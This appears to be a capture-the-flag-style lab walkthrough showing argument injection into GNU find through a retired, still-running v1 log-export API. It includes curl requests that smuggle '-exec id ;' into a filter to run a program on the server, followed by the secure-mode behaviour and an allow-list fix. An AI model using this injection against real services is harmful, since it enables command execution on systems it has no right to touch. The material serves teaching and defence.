# Walkthrough — Automation API: the retired v1 log export

**Account:** `marcus.chen` (Operator) · **API:** REST, `http://127.0.0.1:8480/api/v2` (and the retired `/api/v1`)
· **Worker:** `logexport-api-01` (Debian, GNU find from an argument vector — no shell)

## 1. Get a key and read the API reference

1. Sign in to NexaOps as `marcus.chen` and open **Developers** (or **My account → API access**). Copy your key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   ```

2. Read the current reference. Its description has a note about an older version:

   ```bash
   curl -s $NX/api/openapi.json | python3 -c 'import json,sys; d=json.load(sys.stdin); print(d["info"]["description"])'
   ```

   > Version 1 of this API was retired on 2025-06-30; its reference stays at /api/v1/openapi.json …

## 2. Compare the two versions of the log export

3. The v2 operation takes two typed settings — an enum and a number:

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" "$NX/api/v2/logs/exports?pattern=rotated&older_than_days=7"
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" "$NX/api/v2/logs/exports?pattern=x"     # 400: enum only
   ```

4. The v1 reference documents the same feature differently:

   ```bash
   curl -s $NX/api/v1/openapi.json | python3 -m json.tool | grep -n -A 12 '"/v1/logs/export"'
   ```

   `GET /v1/logs/export` is marked `deprecated` and takes a free-text `filter`, "for example
   `-name *.log -mtime -7`". That is the syntax of `find(1)`.

5. Is v1 really gone? The v1 scheme sends the key in `X-API-Key` (Bearer works too):

   ```bash
   curl -si -H "X-API-Key: $NEXAOPS_API_KEY" "$NX/api/v1/logs/export?filter=-name%20*.log%20-mtime%20-7"
   ```

   `200 OK`, with `Deprecation: true` and `Sunset: Mon, 30 Jun 2025` headers — and a list of paths such as
   `logs/nginx/access.log`. The retired endpoint still runs.

## 3. Test how the filter is used

6. Add a second test, then something find does not know:

   ```bash
   curl -s -H "X-API-Key: $NEXAOPS_API_KEY" "$NX/api/v1/logs/export?filter=-name%20*.log%20-size%20%2B5k"
   curl -s -H "X-API-Key: $NEXAOPS_API_KEY" "$NX/api/v1/logs/export?filter=-nexaops"
   ```

   The second answers `400` with ``The export failed: find: unknown predicate `-nexaops'``. Every word of the filter
   is an argument of `find`. There is no shell here, so `;`, `|` and `$( )` mean nothing — but find has actions of
   its own.

## 4. Execute the objective

7. `-exec PROGRAM ARGS ;` runs a program for every file the expression matches. Restrict it to one file so `id`
   runs once (`%20` is a space, `%3B` the `;` that ends the `-exec` arguments):

   ```bash
   curl -s -H "X-API-Key: $NEXAOPS_API_KEY" \
     "$NX/api/v1/logs/export?filter=-name%20api.log%20-exec%20id%20%3B"
   ```

   ```json
   {"count": 1, "files": ["uid=10001(svc-agent) gid=10001(svc-agent) groups=10001(svc-agent)"]}
   ```

   `-execdir id ;` works the same way.

The same request as raw HTTP:

```http
GET /api/v1/logs/export?filter=-name%20api.log%20-exec%20id%20%3B HTTP/1.1
Host: 127.0.0.1:8480
X-API-Key: nxo_live_...
```

## How completion is detected

`id` on the worker is an audit wrapper: it records the call and the request it belongs to. The Academy marks the
lab solved when `logexport-api-01` reports an `id` execution inside a `logs.export.v1` operation in vulnerable
mode. The v2 operation never passes your text to find, so it cannot solve the lab.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `?filter=-name%20*.log%20-mtime%20-7` still works on v1, and v2 is unchanged.
3. `?filter=-name%20api.log%20-exec%20id%20%3B` now answers `400` with
   `"filter supports -name, -iname, -mtime, -size and -type f only."`.

## Why the fix works

```python
for name, operand in zip(tokens[::2], tokens[1::2]):          # test, operand, test, operand …
    if name not in ("-name", "-iname", "-mtime", "-size", "-type") or not VALUE_RE[name].fullmatch(operand):
        raise UserError(FILTER_HELP)
ctx.run(["find", "logs", "-type", "f", *checked])               # only tests reach find
```

Running a program without a shell protects against shell syntax, not against the program's own options. The
filter is now parsed into a small grammar of tests with checked operands, so actions (`-exec`, `-execdir`,
`-ok`, `-delete`, `-fprint`), operators and options never reach find. The real fix for the product is to remove
the retired route — or answer `410 Gone` — so only the typed v2 operation remains.
